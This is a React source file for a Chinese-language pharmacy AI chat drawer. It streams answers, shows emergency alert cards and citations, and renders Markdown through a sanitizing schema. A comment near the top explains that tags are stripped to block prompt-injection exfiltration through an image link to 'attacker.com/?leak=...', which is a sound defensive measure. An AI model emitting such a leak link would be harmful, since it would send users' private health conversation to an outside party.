'use client'

import { useEffect, useRef, useState } from 'react'
import { useAiChat } from '@/context/AiChatContext'
import { useCoBrand } from '@/components/gate/ModalSequencer'
import { X, Send, ShieldAlert, Stethoscope, Sparkles } from 'lucide-react'
import ReactMarkdown from 'react-markdown'
import remarkGfm from 'remark-gfm'
import rehypeSanitize, { defaultSchema } from 'rehype-sanitize'

// 07 §3.1：安全 Markdown schema（在 defaultSchema 基础上彻底移除 img/iframe/script/style/form，
// 防止通过图片 Markdown ![](https://attacker.com/?leak=...) 窃取上下文 / Prompt Injection）
const safeSchema = {
  ...defaultSchema,
  tagNames: (defaultSchema.tagNames || []).filter(
    (t) => !['img', 'iframe', 'script', 'style', 'form', 'object', 'embed', 'svg', 'math'].includes(t),
  ),
}

// ════════════════════════════════════════════════════════════════
// LC-ONE V4.0 全局 AI 药学协作抽屉（src/components/pharmacy/GlobalAiDrawer.tsx）
// 消费 /api/ai-chat SSE 流：危急熔断红卡 / 打字机 / 来源角标 / 降级提示
// ════════════════════════════════════════════════════════════════

interface Citation {
  title: string
  source: string
}
interface CircuitBreak {
  level: string
  ruleCode: string
  emergencyPhones: string[]
  message: string
}
interface Message {
  role: 'user' | 'assistant'
  content: string
  citations?: Citation[]
  circuitBreak?: CircuitBreak
  triageNote?: string
  error?: string
  streaming?: boolean
}

const QUICK_PROMPTS = ['内地和港版药名怎么对照？', '降压药怎么整片吞服？', '需要随餐还是空腹？', '和红曲保健品能一起吃吗？']

export default function GlobalAiDrawer() {
  const { state, closeDrawer, openOrgGate, openQuiz } = useAiChat()
  const cobrand = useCoBrand()
  const [messages, setMessages] = useState<Message[]>([])
  const [input, setInput] = useState('')
  const [streaming, setStreaming] = useState(false)
  const inputRef = useRef<HTMLInputElement>(null)
  const bottomRef = useRef<HTMLDivElement>(null)

  // 打开时锁滚动 + ESC 关闭 + 聚焦输入框
  useEffect(() => {
    if (!state.open) return
    document.body.style.overflow = 'hidden'
    const onKey = (e: KeyboardEvent) => {
      if (e.key === 'Escape') closeDrawer()
    }
    window.addEventListener('keydown', onKey)
    setTimeout(() => inputRef.current?.focus(), 100)
    return () => {
      document.body.style.overflow = ''
      window.removeEventListener('keydown', onKey)
    }
  }, [state.open, closeDrawer])

  // 自动发送 initialQuery（从 SKU 页唤起时带上下文）
  useEffect(() => {
    if (state.open && state.initialQuery && messages.length === 0 && !streaming) {
      send(state.initialQuery)
    }
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [state.open, state.initialQuery])

  useEffect(() => {
    bottomRef.current?.scrollIntoView({ behavior: 'smooth' })
  }, [messages])

  async function send(query: string) {
    const q = query.trim()
    if (!q || streaming) return
    setInput('')
    setMessages((m) => [...m, { role: 'user', content: q }])
    setStreaming(true)

    // assistant 局部累积状态
    let assistantContent = ''
    let assistantCitations: Citation[] = []
    let assistantCircuitBreak: CircuitBreak | undefined
    let assistantTriageNote: string | undefined
    let assistantError: string | undefined
    let finished = false

    setMessages((m) => [...m, { role: 'assistant', content: '', streaming: true }])

    const flushAssistant = () => {
      setMessages((m) => {
        const next = [...m]
        next[next.length - 1] = {
          role: 'assistant',
          content: assistantContent,
          citations: assistantCitations,
          circuitBreak: assistantCircuitBreak,
          triageNote: assistantTriageNote,
          error: assistantError,
          streaming: !finished,
        }
        return next
      })
    }

    try {
      const res = await fetch('/api/ai-chat', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          mode: state.mode,
          query: q,
          drugFamilyId: state.drugFamilyId,
          skuId: state.skuId,
        }),
      })

      if (!res.ok || !res.body) {
        if (res.status === 403) {
          assistantError = '请先绑定机构管理码后再使用药学协作服务'
          openOrgGate()
        } else {
          assistantError = `请求失败（HTTP ${res.status}）`
        }
        finished = true
        flushAssistant()
        setStreaming(false)
        return
      }

      const reader = res.body.getReader()
      const decoder = new TextDecoder()
      let buffer = ''

      while (true) {
        const { done, value } = await reader.read()
        if (done) break
        buffer += decoder.decode(value, { stream: true })
        const events = buffer.split('\n\n')
        buffer = events.pop() || ''
        for (const evt of events) {
          const lines = evt.split('\n')
          const eventType = lines.find((l) => l.startsWith('event:'))?.slice(6).trim()
          const dataLine = lines.find((l) => l.startsWith('data:'))?.slice(5).trim()
          if (!dataLine) continue
          let data: Record<string, unknown> = {}
          try {
            data = JSON.parse(dataLine)
          } catch {
            continue
          }

          switch (eventType) {
            case 'circuit_break':
              assistantCircuitBreak = data as unknown as CircuitBreak
              finished = true
              break
            case 'delta':
              assistantContent += (data.text as string) || ''
              break
            case 'citations':
              assistantCitations = data as unknown as Citation[]
              break
            case 'triage':
              assistantTriageNote = ((data.hits as { message?: string }[]) || []).map((h) => h.message).filter(Boolean).join('\n')
              break
            case 'quiz_required':
              assistantError = '检测到高危风险因素，请先完成 5 项安全自检'
              finished = true
              openQuiz({ drugFamilyId: state.drugFamilyId, skuId: state.skuId })
              break
            case 'error':
              assistantError = (data.message as string) || '服务异常，请稍后重试'
              break
            case 'done':
              finished = true
              break
          }
          flushAssistant()
        }
      }
      finished = true
      flushAssistant()
    } catch {
      assistantError = '网络异常，请重试'
      finished = true
      flushAssistant()
    } finally {
      setStreaming(false)
    }
  }

  if (!state.open) return null

  return (
    <div className="fixed inset-0 z-[60]" role="dialog" aria-modal="true">
      {/* 遮罩 */}
      <div className="absolute inset-0 bg-black/40 backdrop-blur-sm" onClick={closeDrawer} />

      {/* 抽屉面板：桌面右侧滑出 / 移动端全屏 */}
      <div className="absolute right-0 top-0 h-full w-full sm:max-w-[460px] bg-white shadow-2xl flex flex-col">
        {/* Header */}
        <div className="flex items-center justify-between px-5 py-4 border-b border-gray-100 bg-[var(--brand-navy)] text-white">
          <div className="flex items-center gap-2.5">
            {state.mode === 'doctor' ? <Stethoscope className="w-5 h-5" /> : <Sparkles className="w-5 h-5" />}
            <div>
              <p className="text-sm font-semibold leading-tight">{cobrand?.orgName ? `${cobrand.orgName} · 智能健康顾问` : '港壹医药学协作'}</p>
              <p className="text-[11px] text-white/70">{state.mode === 'doctor' ? '内地医生学术参考' : '用药科普 · 权益包顾问 · 香港药剂师支持'}</p>
            </div>
          </div>
          <button onClick={closeDrawer} className="p-1.5 rounded-lg hover:bg-white/10 transition-colors" aria-label="关闭">
            <X className="w-5 h-5" />
          </button>
        </div>

        {/* 消息区 */}
        <div className="flex-1 overflow-y-auto px-4 py-4 space-y-4">
          {messages.length === 0 && (
            <div className="text-center pt-10">
              <div className="w-14 h-14 mx-auto rounded-2xl bg-[var(--brand-navy)]/5 flex items-center justify-center mb-3">
                <ShieldAlert className="w-7 h-7 text-[var(--brand-gold)]" />
              </div>
              <p className="text-gray-700 font-semibold">专属药学协作服务</p>
              <p className="text-sm text-gray-500 mt-1">香港注册药剂师支持 · 危急症状即时熔断</p>
              <div className="mt-5 space-y-2">
                {QUICK_PROMPTS.map((p) => (
                  <button key={p} onClick={() => send(p)} className="block w-full text-left px-4 py-2.5 rounded-xl border border-gray-200 text-sm text-gray-600 hover:border-[var(--brand-navy)]/30 hover:bg-gray-50 transition-colors">
                    {p}
                  </button>
                ))}
              </div>
            </div>
          )}

          {messages.map((msg, i) => (
            <div key={i} className={msg.role === 'user' ? 'flex justify-end' : 'flex justify-start'}>
              <div className={`max-w-[85%] rounded-2xl px-4 py-3 text-sm leading-relaxed whitespace-pre-wrap ${
                msg.role === 'user' ? 'bg-[var(--brand-navy)] text-white rounded-br-sm' : 'bg-gray-50 text-gray-800 rounded-bl-sm'
              }`}>
                {/* 危急熔断红卡 */}
                {msg.circuitBreak && (
                  <div className="mb-2 bg-[#DC2626] text-white rounded-xl p-3">
                    <div className="flex items-center gap-2 font-bold">
                      <ShieldAlert className="w-5 h-5" /> 紧急提醒
                    </div>
                    <p className="mt-1.5 text-sm">{msg.circuitBreak.message}</p>
                    <div className="mt-2 flex gap-2">
                      {msg.circuitBreak.emergencyPhones.map((tel) => (
                        <a key={tel} href={`tel:${tel}`} className="px-3 py-1.5 bg-white text-[#DC2626] font-bold rounded-lg text-xs">
                          拨打 {tel}
                        </a>
                      ))}
                    </div>
                  </div>
                )}
                {msg.content && (
                  <div className="prose prose-sm max-w-none ai-markdown">
                    <ReactMarkdown remarkPlugins={[remarkGfm]} rehypePlugins={[[rehypeSanitize, safeSchema]]}>
                      {msg.content}
                    </ReactMarkdown>
                  </div>
                )}
                {msg.streaming && msg.content && <span className="inline-block w-1.5 h-4 bg-gray-400 animate-pulse align-middle ml-0.5" />}

                {/* DDI 转药剂师提示 */}
                {msg.triageNote && (
                  <div className="mt-2 bg-[#FEF3C7] border border-status-warn/20 rounded-lg p-2.5 text-xs text-status-warn">
                    ⚠️ {msg.triageNote}
                  </div>
                )}

                {/* 降级/错误提示 */}
                {msg.error && <div className="mt-2 text-xs text-status-warn">ℹ️ {msg.error}</div>}

                {/* 来源角标 */}
                {msg.citations && msg.citations.length > 0 && (
                  <div className="mt-2 pt-2 border-t border-gray-100 space-y-0.5">
                    {msg.citations.slice(0, 3).map((c, j) => (
                      <p key={j} className="text-[10px] text-gray-400">· {c.title}｜{c.source}</p>
                    ))}
                  </div>
                )}
              </div>
            </div>
          ))}
          <div ref={bottomRef} />
        </div>

        {/* 输入区 */}
        <div className="px-4 py-3 border-t border-gray-100 bg-white pb-[calc(env(safe-area-inset-bottom)+12px)]">
          <div className="flex items-center gap-2">
            <input
              ref={inputRef}
              value={input}
              onChange={(e) => setInput(e.target.value)}
              onKeyDown={(e) => e.key === 'Enter' && send(input)}
              placeholder="输入用药问题，如「冠脂妥怎么吃」…"
              className="flex-1 px-4 py-2.5 rounded-xl border border-gray-200 text-sm focus:outline-none focus:border-[var(--brand-navy)]/40 focus:ring-2 focus:ring-[var(--brand-navy)]/10"
            />
            <button
              onClick={() => send(input)}
              disabled={streaming || !input.trim()}
              className="p-2.5 rounded-xl bg-[var(--brand-navy)] text-white disabled:opacity-40 hover:bg-[#123a66] transition-colors"
              aria-label="发送"
            >
              <Send className="w-4 h-4" />
            </button>
          </div>
          <p className="mt-2 text-[10px] text-gray-400 text-center">
            本服务不构成诊断；处方药须凭香港注册医生处方与药剂师审核
          </p>
        </div>
      </div>
    </div>
  )
}
